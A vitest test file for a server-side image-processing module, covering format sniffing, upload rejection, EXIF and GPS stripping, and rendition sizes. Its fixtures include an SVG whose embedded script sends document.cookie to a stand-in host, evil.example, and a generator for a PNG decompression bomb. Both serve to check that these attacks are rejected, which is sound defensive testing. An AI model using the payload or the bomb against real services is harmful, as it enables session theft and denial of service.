import zlib from 'node:zlib'
import sharp from 'sharp'
import { afterEach, describe, expect, it, vi } from 'vitest'

// `server-only` throws by design outside a React Server Component graph. The
// module under test is server code; the marker carries no behaviour.
vi.mock('server-only', () => ({}))

import { __resetEnvForTests } from './env'
import { AppError } from './errors'
import {
  IMAGE_PURPOSE_SPECS,
  MAX_IMAGE_DIMENSION,
  processImage,
  sniffImageFormat,
} from './images'

// ---------------------------------------------------------------------------
// Fixtures
// ---------------------------------------------------------------------------

const EXIF_MARKER = 'Roro-Test-Camera'
const GPS_MARKER = '51/1 30/1 0/1'

function solid(width: number, height: number) {
  return sharp({
    create: { width, height, channels: 3, background: '#3366aa' },
  })
}

async function jpegWithExif(width = 1200, height = 900): Promise<Buffer> {
  return solid(width, height)
    .withExif({
      IFD0: { Copyright: EXIF_MARKER, Software: EXIF_MARKER },
      // The location a phone camera silently attaches to every photo.
      IFD3: { GPSLatitudeRef: 'N', GPSLatitude: GPS_MARKER, GPSLongitudeRef: 'W', GPSLongitude: GPS_MARKER },
    })
    .jpeg()
    .toBuffer()
}

function pngOfSize(width: number, height: number): Promise<Buffer> {
  return solid(width, height).png().toBuffer()
}

function crc32(buffer: Buffer): number {
  let crc = 0xffffffff
  for (const byte of buffer) {
    let c = (crc ^ byte) & 0xff
    for (let k = 0; k < 8; k += 1) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1
    crc = c ^ (crc >>> 8)
  }
  return (crc ^ 0xffffffff) >>> 0
}

function pngChunk(type: string, data: Buffer): Buffer {
  const length = Buffer.alloc(4)
  length.writeUInt32BE(data.length)
  const typed = Buffer.concat([Buffer.from(type, 'ascii'), data])
  const checksum = Buffer.alloc(4)
  checksum.writeUInt32BE(crc32(typed))
  return Buffer.concat([length, typed, checksum])
}

/**
 * A decompression bomb: a few dozen bytes on disk that declare a canvas of
 * `width × height` pixels. Decoding one is how an image endpoint is turned into
 * an out-of-memory kill.
 */
function decompressionBomb(width: number, height: number): Buffer {
  const signature = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
  const ihdr = Buffer.alloc(13)
  ihdr.writeUInt32BE(width, 0)
  ihdr.writeUInt32BE(height, 4)
  ihdr[8] = 8 // bit depth
  return Buffer.concat([
    signature,
    pngChunk('IHDR', ihdr),
    pngChunk('IDAT', zlib.deflateSync(Buffer.alloc(1024))),
    pngChunk('IEND', Buffer.alloc(0)),
  ])
}

const SVG = Buffer.from(
  '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64">' +
    '<script>fetch("https://evil.example/"+document.cookie)</script>' +
    '<rect width="64" height="64" fill="red"/></svg>',
)

async function expectAppError(promise: Promise<unknown>, code: string): Promise<AppError> {
  try {
    await promise
  } catch (error) {
    expect(error).toBeInstanceOf(AppError)
    expect((error as AppError).code).toBe(code)
    return error as AppError
  }
  throw new Error('expected the call to reject')
}

afterEach(() => {
  __resetEnvForTests()
})

// ---------------------------------------------------------------------------

describe('sniffImageFormat', () => {
  it('identifies real containers from their bytes', async () => {
    expect(sniffImageFormat(await jpegWithExif(20, 20))).toBe('jpeg')
    expect(sniffImageFormat(await pngOfSize(20, 20))).toBe('png')
    expect(sniffImageFormat(await solid(20, 20).webp().toBuffer())).toBe('webp')
    expect(sniffImageFormat(await solid(20, 20).gif().toBuffer())).toBe('gif')
  })

  it('flags SVG however it is dressed up', () => {
    expect(sniffImageFormat(SVG)).toBe('svg')
    expect(sniffImageFormat(Buffer.concat([Buffer.from('\n\t  '), SVG]))).toBe('svg')
    expect(sniffImageFormat(Buffer.from(`<?xml version="1.0"?>\n${SVG.toString()}`))).toBe('svg')
    expect(sniffImageFormat(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), SVG]))).toBe('svg')
  })

  it('does not recognise things that are not images', () => {
    expect(sniffImageFormat(Buffer.from('this is plainly not an image at all'))).toBeNull()
    expect(sniffImageFormat(Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n'))).toBeNull()
    expect(sniffImageFormat(Buffer.from('MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00'))).toBeNull()
    expect(sniffImageFormat(Buffer.alloc(0))).toBeNull()
  })
})

describe('processImage — what it refuses', () => {
  it('rejects bytes that are not an image, whatever they claim to be', async () => {
    await expectAppError(
      processImage(Buffer.from('GIF-ish text pretending very hard'), { purpose: 'AVATAR' }),
      'UNSUPPORTED_MEDIA_TYPE',
    )
  })

  it('rejects SVG outright', async () => {
    const error = await expectAppError(processImage(SVG, { purpose: 'POST_IMAGE' }), 'UNSUPPORTED_MEDIA_TYPE')
    expect(error.message).toMatch(/SVG/i)
  })

  it('rejects an empty upload', async () => {
    await expectAppError(processImage(Buffer.alloc(0), { purpose: 'AVATAR' }), 'BAD_REQUEST')
  })

  it('rejects a purpose that does not take images', async () => {
    await expectAppError(processImage(await pngOfSize(32, 32), { purpose: 'AUDIO_MASTER' }), 'BAD_REQUEST')
  })

  it('rejects a file above the caller-supplied ceiling', async () => {
    const png = await pngOfSize(400, 400)
    await expectAppError(processImage(png, { purpose: 'AVATAR', maxBytes: 32 }), 'PAYLOAD_TOO_LARGE')
  })

  it('rejects a file above the configured upload limit', async () => {
    __resetEnvForTests({ ...process.env, MAX_IMAGE_UPLOAD_BYTES: '512' })
    const png = await pngOfSize(400, 400)
    expect(png.byteLength).toBeGreaterThan(512)
    await expectAppError(processImage(png, { purpose: 'AVATAR' }), 'PAYLOAD_TOO_LARGE')
  })

  it('rejects a decompression bomb from its header, without decoding it', async () => {
    const bomb = decompressionBomb(40_000, 40_000)
    // 1.6 billion pixels declared in well under a kilobyte of file.
    expect(bomb.byteLength).toBeLessThan(1024)

    const started = Date.now()
    await expectAppError(processImage(bomb, { purpose: 'POST_IMAGE' }), 'PAYLOAD_TOO_LARGE')
    // A decode attempt would allocate gigabytes; refusing on the header is
    // instant, and that speed is the observable proof it never decoded.
    expect(Date.now() - started).toBeLessThan(2_000)
  })

  it('rejects a genuine image that is absurdly long on one edge', async () => {
    const wide = await pngOfSize(MAX_IMAGE_DIMENSION + 1, 4)
    await expectAppError(processImage(wide, { purpose: 'POST_IMAGE' }), 'PAYLOAD_TOO_LARGE')
  })
})

describe('processImage — metadata stripping', () => {
  it('drops EXIF, including the location a camera attached to the photo', async () => {
    const source = await jpegWithExif()
    // The fixture must actually carry what we claim to strip.
    expect((await sharp(source).metadata()).exif).toBeTruthy()
    expect(source.includes(Buffer.from(EXIF_MARKER))).toBe(true)

    const result = await processImage(source, { purpose: 'AVATAR' })
    expect(result.source.hadMetadata).toBe(true)

    for (const variant of result.variants) {
      const metadata = await sharp(variant.buffer).metadata()
      expect(metadata.exif).toBeUndefined()
      expect(metadata.xmp).toBeUndefined()
      expect(variant.buffer.includes(Buffer.from(EXIF_MARKER))).toBe(false)
    }
  })
})

describe('processImage — renditions', () => {
  it('emits a WebP primary, a JPEG fallback and both thumbnails', async () => {
    const result = await processImage(await pngOfSize(2000, 2000), { purpose: 'TRACK_ARTWORK' })

    expect(result.variants.map((variant) => variant.variant)).toEqual([
      'primary',
      'primary-jpeg',
      'thumb',
      'thumb-jpeg',
    ])
    expect(result.primary.mimeType).toBe('image/webp')
    expect(result.fallback.mimeType).toBe('image/jpeg')
    expect(result.thumbnail.mimeType).toBe('image/webp')
    expect(result.thumbnailFallback.mimeType).toBe('image/jpeg')

    for (const variant of result.variants) {
      expect(variant.byteSize).toBe(variant.buffer.byteLength)
      expect(variant.byteSize).toBeGreaterThan(0)
      const decoded = await sharp(variant.buffer).metadata()
      expect(decoded.width).toBe(variant.width)
      expect(decoded.height).toBe(variant.height)
    }

    const spec = IMAGE_PURPOSE_SPECS.TRACK_ARTWORK
    expect(result.primary.width).toBe(spec.width)
    expect(result.thumbnail.width).toBe(spec.thumbWidth)
    expect(result.thumbnail.byteSize).toBeLessThan(result.primary.byteSize)
  })

  it('crops to the frame the slot renders, whatever the source aspect ratio', async () => {
    const result = await processImage(await pngOfSize(1600, 800), { purpose: 'AVATAR' })
    const spec = IMAGE_PURPOSE_SPECS.AVATAR
    expect([result.primary.width, result.primary.height]).toEqual([spec.width, spec.height])
  })

  it('keeps the author’s framing for photographic purposes', async () => {
    const result = await processImage(await pngOfSize(3000, 1500), { purpose: 'POST_IMAGE' })
    expect(result.primary.width / result.primary.height).toBeCloseTo(2, 2)
    expect(result.primary.width).toBeLessThanOrEqual(IMAGE_PURPOSE_SPECS.POST_IMAGE.width)
  })

  it('never upscales a small source', async () => {
    const result = await processImage(await pngOfSize(48, 48), { purpose: 'AVATAR' })
    expect(result.primary.width).toBe(48)
    expect(result.primary.height).toBe(48)
  })

  it('re-encodes to WebP even when the upload was already WebP', async () => {
    const source = await solid(900, 900).webp().toBuffer()
    const result = await processImage(source, { purpose: 'PORTFOLIO_ARTWORK' })
    expect(result.source.container).toBe('webp')
    expect(result.primary.buffer.equals(source)).toBe(false)
  })
})
